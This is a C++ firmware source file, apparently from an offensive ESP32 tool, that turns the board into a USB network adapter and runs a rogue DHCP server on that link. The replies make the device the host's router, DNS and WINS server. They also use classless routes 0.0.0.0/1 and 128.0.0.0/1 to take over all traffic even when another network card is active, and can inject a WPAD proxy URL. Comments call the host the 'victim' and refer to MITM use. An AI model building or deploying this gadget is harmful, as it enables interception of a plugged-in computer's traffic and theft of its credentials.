// ============================================================================
//  USB NCM network-gadget core - implementation. See usb_ncm.h for the finding
//  (NCM is already compiled + wired in m5stack:esp32 3.3.10; no vendoring).
//
//  This bridges the built-in TinyUSB CDC-NCM class driver to an lwIP netif, the
//  same shape as the V1 glue (firmwares/src/lockpicker_glue.c) that shipped and
//  ran, with two differences forced by the newer core:
//    1. NCM instead of RNDIS (RNDIS is not compiled in this core; NCM binds
//       natively on Windows 10/11, macOS and Linux).
//    2. NO usbd_app_driver_get_cb(): the NCM driver is in the built-in usbd
//       table already, so re-registering it would double-list the class.
//  The three tud_network_* callbacks override the core's weak defaults.
// ============================================================================
#include "usb_ncm.h"

#include <Arduino.h>

#include "soc/soc_caps.h"

#if defined(SOC_USB_OTG_SUPPORTED) && SOC_USB_OTG_SUPPORTED && defined(CONFIG_TINYUSB_ENABLED) && CONFIG_TINYUSB_ENABLED

#include <USB.h>
#include <cstring>

// All of these ship their own `extern "C"` guards, so they are included plainly
// (wrapping esp32-hal-tinyusb.h, which pulls esp32-hal.h, in our own extern "C"
// would break its C++ includes).
#include "esp32-hal-tinyusb.h"   // tinyusb_enable_interface, USB_INTERFACE_CUSTOM,
                                 // tinyusb_add_string_descriptor, EP allocators,
                                 // and (via tusb.h) TUD_CDC_NCM_DESCRIPTOR + the
                                 // tud_network_* API.
#include "lwip/netif.h"
#include "lwip/etharp.h"
#include "lwip/tcpip.h"
#include "lwip/ip_addr.h"
#include "lwip/udp.h"
#include "netif/ethernet.h"
#include "esp_netif.h"           // esp_netif_init(): guarantees the TCP/IP task
                                 // exists before netif_add (else the gadget's
                                 // first lwIP call crashes on a null mailbox).

#ifndef CFG_TUD_NET_MTU
#define CFG_TUD_NET_MTU 1514
#endif

namespace {

// ---- gadget MAC (device side). 0x02 in the first octet = locally administered.
// net_device.h declares this extern; the NCM notification path reads it.
// (defined at file scope below as a C symbol)

struct netif  s_netif;
bool          s_added    = false;   // interface descriptor registered
bool          s_netif_up = false;

// descriptor state filled by begin(), read by the C descriptor callback
uint8_t  s_ep_notif = 0, s_ep_in = 0, s_ep_out = 0;
uint8_t  s_str_desc = 0, s_str_mac = 0;

// DHCP server state (copied in before the tcpip-thread callback runs)
struct udp_pcb*     s_dhcp_pcb = nullptr;
uint8_t             s_dhcp_yi[4]  = {0};
uint8_t             s_dhcp_srv[4] = {0};
char                s_dhcp_wpad[96] = {0};
volatile uint32_t   s_dhcp_leases = 0;

inline void unpack4(uint32_t ip, uint8_t out[4]) {
  out[0] = (ip >> 24) & 0xFF; out[1] = (ip >> 16) & 0xFF;
  out[2] = (ip >> 8) & 0xFF;  out[3] = ip & 0xFF;
}

}  // namespace

// ---- gadget MAC, C linkage to match the TinyUSB extern -----------------------
extern "C" uint8_t tud_network_mac_address[6] = { 0x02, 0x02, 0x84, 0x6A, 0x96, 0x00 };

// ============================================================================
//  1) USB descriptor callback (CDC-NCM), injected via USB_INTERFACE_CUSTOM.
// ============================================================================
extern "C" uint16_t evil_usbncm_desc_cb(uint8_t* dst, uint8_t* itf) {
  uint8_t itfnum = *itf;
  uint8_t desc[] = {
    TUD_CDC_NCM_DESCRIPTOR(itfnum, s_str_desc, s_str_mac,
                           s_ep_notif, 16 /*notif size*/,
                           s_ep_out, s_ep_in, CFG_TUD_ENDPOINT_SIZE,
                           CFG_TUD_NET_MTU /*max segment*/,
                           16 /*notif bInterval*/, 0 /*capability*/)
  };
  memcpy(dst, desc, sizeof(desc));
  *itf = (uint8_t)(itfnum + 2);   // NCM = control interface + data interface
  return (uint16_t)sizeof(desc);
}

// ============================================================================
//  2) TinyUSB <-> lwIP frame callbacks (override the core's weak defaults).
// ============================================================================
extern "C" bool tud_network_recv_cb(const uint8_t* src, uint16_t size) {
  if (!size) return true;
  if (!s_netif_up) { tud_network_recv_renew(); return true; }   // drop until up
  struct pbuf* p = pbuf_alloc(PBUF_RAW, size, PBUF_POOL);
  if (!p) return false;   // no buffer: driver will re-offer the same frame
  pbuf_take(p, src, size);
  if (s_netif.input(p, &s_netif) != ERR_OK) pbuf_free(p);
  tud_network_recv_renew();
  return true;
}

extern "C" uint16_t tud_network_xmit_cb(uint8_t* dst, void* ref, uint16_t arg) {
  (void)arg;
  struct pbuf* p = (struct pbuf*)ref;
  return pbuf_copy_partial(p, dst, p->tot_len, 0);
}

extern "C" void tud_network_init_cb(void) { /* nothing to reset */ }

// ============================================================================
//  3) lwIP netif link output -> TinyUSB.
// ============================================================================
extern "C" {

static err_t usbncm_linkoutput(struct netif* n, struct pbuf* p) {
  (void)n;
  if (!tud_ready()) return ERR_USE;
  if (tud_network_can_xmit(p->tot_len)) {
    tud_network_xmit(p, 0);
    return ERR_OK;
  }
  return ERR_OK;   // can't xmit right now: drop (best-effort, like V1 PoC)
}

static err_t usbncm_netif_init(struct netif* n) {
  n->mtu        = CFG_TUD_NET_MTU;
  n->flags      = NETIF_FLAG_BROADCAST | NETIF_FLAG_ETHARP | NETIF_FLAG_LINK_UP | NETIF_FLAG_UP;
  n->name[0]    = 'u';
  n->name[1]    = '0';
  n->linkoutput = usbncm_linkoutput;
  n->output     = etharp_output;
  n->hwaddr_len = 6;
  memcpy(n->hwaddr, tud_network_mac_address, 6);
  n->hwaddr[5] ^= 0x01;   // lwIP-side MAC must differ from the host-side MAC
  return ERR_OK;
}

}  // extern "C"

// ============================================================================
//  4) DHCP server (raw lwIP). Reply broadcast on the GADGET netif only.
// ============================================================================
extern "C" {

static void usbncm_dhcp_recv(void* arg, struct udp_pcb* pcb, struct pbuf* pb,
                             const ip_addr_t* a, u16_t pt) {
  (void)arg; (void)a; (void)pt;
  if (!pb) return;
  uint8_t* in = (uint8_t*)pb->payload; uint16_t len = pb->len;
  if (len >= 240 && in[0] == 1 &&
      in[236] == 0x63 && in[237] == 0x82 && in[238] == 0x53 && in[239] == 0x63) {
    uint8_t type = 0;
    { int i = 240; while (i < len) { uint8_t c = in[i]; if (c == 255) break;
        if (c == 0) { i++; continue; } if (i + 1 >= len) break;
        if (c == 53) { if (i + 2 < len) type = in[i + 2]; break; } i += 2 + in[i + 1]; } }
    uint8_t reply = (type == 1) ? 2 : (type == 3) ? 5 : 0;   // DISCOVER->OFFER, REQUEST->ACK
    if (reply) {
      struct pbuf* rp = pbuf_alloc(PBUF_TRANSPORT, 400, PBUF_RAM);
      if (rp) {
        uint8_t* o2 = (uint8_t*)rp->payload; memset(o2, 0, 400);
        o2[0] = 2; o2[1] = 1; o2[2] = 6; memcpy(o2 + 4, in + 4, 4);   // op/htype/hlen + xid
        memcpy(o2 + 16, s_dhcp_yi, 4);                                 // yiaddr
        memcpy(o2 + 20, s_dhcp_srv, 4);                                // siaddr
        memcpy(o2 + 28, in + 28, 16);                                  // chaddr
        o2[236] = 0x63; o2[237] = 0x82; o2[238] = 0x53; o2[239] = 0x63; // magic cookie
        int o = 240;
        o2[o++] = 53; o2[o++] = 1; o2[o++] = reply;                    // message type
        o2[o++] = 54; o2[o++] = 4; memcpy(o2 + o, s_dhcp_srv, 4); o += 4; // server id
        o2[o++] = 51; o2[o++] = 4; o2[o++] = 0; o2[o++] = 0; o2[o++] = 0x0E; o2[o++] = 0x10; // lease 3600s
        o2[o++] = 1;  o2[o++] = 4; o2[o++] = 255; o2[o++] = 255; o2[o++] = 255; o2[o++] = 0;  // netmask /24
        o2[o++] = 3;  o2[o++] = 4; memcpy(o2 + o, s_dhcp_srv, 4); o += 4; // router = self
        o2[o++] = 6;  o2[o++] = 4; memcpy(o2 + o, s_dhcp_srv, 4); o += 4; // DNS = self
        o2[o++] = 44; o2[o++] = 4; memcpy(o2 + o, s_dhcp_srv, 4); o += 4; // WINS/NBNS = self (V1 opt44) -> victim unicast-NBNS to us
        // option 121 classless static routes: 0.0.0.0/1 + 128.0.0.0/1 via self
        // (win the default route even against a second live NIC) - V1 lockpicker opt121
        o2[o++] = 121; o2[o++] = 12;
        o2[o++] = 1; o2[o++] = 0;   memcpy(o2 + o, s_dhcp_srv, 4); o += 4;   // 0.0.0.0/1 -> self
        o2[o++] = 1; o2[o++] = 128; memcpy(o2 + o, s_dhcp_srv, 4); o += 4;   // 128.0.0.0/1 -> self
        if (s_dhcp_wpad[0]) {                                           // option 252 WPAD
          uint8_t wl = (uint8_t)strlen(s_dhcp_wpad);
          o2[o++] = 252; o2[o++] = wl; memcpy(o2 + o, s_dhcp_wpad, wl); o += wl;
        }
        o2[o++] = 255;                                                  // end
        pbuf_realloc(rp, o);
        if (s_netif_up) udp_sendto_if(pcb, rp, IP_ADDR_BROADCAST, 68, &s_netif);
        pbuf_free(rp);
        if (reply == 5) s_dhcp_leases++;
      }
    }
  }
  pbuf_free(pb);
}

static void usbncm_dhcp_start_cb(void* arg) {   // runs in the tcpip thread
  (void)arg;
  if (s_dhcp_pcb) return;
  s_dhcp_pcb = udp_new();
  if (s_dhcp_pcb) { udp_bind(s_dhcp_pcb, IP_ANY_TYPE, 67); udp_recv(s_dhcp_pcb, usbncm_dhcp_recv, nullptr); }
}

static void usbncm_dhcp_stop_cb(void* arg) {    // runs in the tcpip thread
  (void)arg;
  if (s_dhcp_pcb) { udp_remove(s_dhcp_pcb); s_dhcp_pcb = nullptr; }
}

}  // extern "C"

// ============================================================================
//  Public API
// ============================================================================
namespace evil {
namespace usbncm {

bool active() { return s_netif_up; }
struct netif* gadgetNetif() { return s_netif_up ? &s_netif : nullptr; }

bool begin(uint32_t gadgetIp, uint32_t mask, bool makeDefault) {
  if (s_netif_up) return true;            // already up this session
  if (s_added)    return false;           // half-begun earlier: refuse

  esp_netif_init();                       // idempotent; ensures the TCP/IP task

  // 1) endpoint + string descriptors, then register the interface BEFORE USB.begin().
  //    IN endpoints must carry the 0x80 direction bit (the core returns the raw
  //    number); OUT endpoint stays bare. Same convention as V1 glue / USBMSC.
  s_ep_notif = (uint8_t)(0x80 | tinyusb_get_free_in_endpoint());
  s_ep_in    = (uint8_t)(0x80 | tinyusb_get_free_in_endpoint());
  s_ep_out   = tinyusb_get_free_out_endpoint();

  // STATIC: tinyusb_add_string_descriptor() stores the POINTER, not a copy. As a stack local
  // this string was garbage by the time the host asked for it -> "iMacAddress (??)" ->
  // cdc_ncm refused to bind -> the host never got a USB NIC (Lockpicker/MITM "no switch").
  static char macStr[13];
  snprintf(macStr, sizeof macStr, "%02X%02X%02X%02X%02X%02X",
           tud_network_mac_address[0], tud_network_mac_address[1], tud_network_mac_address[2],
           tud_network_mac_address[3], tud_network_mac_address[4], tud_network_mac_address[5]);
  s_str_desc = tinyusb_add_string_descriptor("Evil NCM");
  s_str_mac  = tinyusb_add_string_descriptor(macStr);

  if (tinyusb_enable_interface(USB_INTERFACE_CUSTOM, TUD_CDC_NCM_DESC_LEN, &evil_usbncm_desc_cb) != ESP_OK)
    return false;
  s_added = true;

  USB.begin();   // hand the OTG PHY to TinyUSB and start enumerating

  // 2) netif up at gadgetIp/mask, inside the tcpip lock.
  ip4_addr_t ip, nm, gw;
  ip.addr = lwip_htonl(gadgetIp);
  nm.addr = lwip_htonl(mask);
  gw.addr = 0;
  LOCK_TCPIP_CORE();
  netif_add(&s_netif, &ip, &nm, &gw, nullptr, usbncm_netif_init, tcpip_input);
  if (makeDefault) netif_set_default(&s_netif);
  netif_set_up(&s_netif);
  UNLOCK_TCPIP_CORE();
  s_netif_up = true;
  return true;
}

void setDefault(bool gadgetIsDefault) {
  if (!s_netif_up) return;
  LOCK_TCPIP_CORE();
  if (gadgetIsDefault) netif_set_default(&s_netif);
  UNLOCK_TCPIP_CORE();
}

struct netif* defaultToWifi() {
  struct netif* chosen = nullptr;
  LOCK_TCPIP_CORE();
  struct netif* n;
  NETIF_FOREACH(n) {
    if (n == &s_netif) continue;
    if (netif_is_up(n) && !ip4_addr_isany(netif_ip4_addr(n))) { netif_set_default(n); chosen = n; break; }
  }
  UNLOCK_TCPIP_CORE();
  return chosen;
}

void dhcpStart(uint32_t yiaddr, uint32_t serverIp, const char* wpadUrl) {
  unpack4(yiaddr, s_dhcp_yi);
  unpack4(serverIp, s_dhcp_srv);
  if (wpadUrl && wpadUrl[0]) { strncpy(s_dhcp_wpad, wpadUrl, sizeof s_dhcp_wpad - 1); s_dhcp_wpad[sizeof s_dhcp_wpad - 1] = 0; }
  else s_dhcp_wpad[0] = 0;
  s_dhcp_leases = 0;
  tcpip_callback(usbncm_dhcp_start_cb, nullptr);
}

void dhcpStop() { tcpip_callback(usbncm_dhcp_stop_cb, nullptr); }
uint32_t dhcpLeases() { return s_dhcp_leases; }

}  // namespace usbncm
}  // namespace evil

#else   // ---- board without USB-OTG / TinyUSB: inert stubs so every board builds

namespace evil {
namespace usbncm {
bool begin(uint32_t, uint32_t, bool) { return false; }
bool active() { return false; }
struct netif* gadgetNetif() { return nullptr; }
void setDefault(bool) {}
struct netif* defaultToWifi() { return nullptr; }
void dhcpStart(uint32_t, uint32_t, const char*) {}
void dhcpStop() {}
uint32_t dhcpLeases() { return 0; }
}  // namespace usbncm
}  // namespace evil

#endif
